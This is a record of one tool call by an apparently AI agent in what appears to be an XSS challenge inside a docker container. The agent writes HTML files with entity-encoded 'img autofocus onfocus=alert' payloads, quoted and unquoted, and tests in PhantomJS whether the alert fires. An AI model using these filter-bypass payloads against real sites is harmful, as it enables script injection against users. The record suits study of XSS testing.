# Action Call Record

## Action

- Name: directly_call_tool
- Human Readable Thought: 

## Params

```json
{"@action":"directly_call_tool","directly_call_reason":"对比无引号与带引号属性值在 PhantomJS 中的实体解码与 alert 触发差异","directly_call_tool_name":"bash","directly_call_tool_params":{"accepted-exit-codes":"0,1,124","command":"docker exec c627181b3527 sh -c 'cd /python-docker; printf \"%s\" \"\u003chtml\u003e\u003cbody\u003e\u003cimg src=x autofocus onfocus=alert\u0026#40;1\u0026#41;\u003e\u003c/body\u003e\u003c/html\u003e\" \u003e /tmp/t4.html; printf \"%s\" \"\u003chtml\u003e\u003cbody\u003e\u003cimg src=x autofocus onfocus=\\\"alert\u0026#40;1\u0026#41;\\\"\u003e\u003c/body\u003e\u003c/html\u003e\" \u003e /tmp/t5.html; printf \"%s\" \"\u003chtml\u003e\u003cbody\u003e\u003cimg src=x autofocus onfocus=\\\"alert\u0026#40;\u0026#39;XSS\u0026#39;\u0026#41;\\\"\u003e\u003c/body\u003e\u003c/html\u003e\" \u003e /tmp/t6.html; for f in t4 t5 t6; do echo \"== $f\"; cat /tmp/$f.html; echo; printf \"%s\\n\" \"file:///tmp/$f.html\" | QT_QPA_PLATFORM=phantom timeout 20 phantomjs check.js 2\u003e\u00261 | head -4; echo; done; rm -f /tmp/t4.html /tmp/t5.html /tmp/t6.html' 2\u003e\u00261 | head -40","timeout":90},"identifier":"probe_quoted_attr"}
```

